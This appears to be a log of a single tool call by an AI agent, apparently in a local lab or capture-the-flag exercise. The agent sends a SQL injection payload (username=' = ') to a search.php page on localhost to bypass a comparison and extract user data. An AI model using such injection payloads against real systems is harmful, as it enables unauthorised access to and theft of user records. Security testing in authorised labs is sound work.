# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if response \u003e372B and contains 'User exists' then SQLi via = operator works and we can extract user data","directly_call_identifier":"sqli_equals_operator_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=' = '","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"}}
```

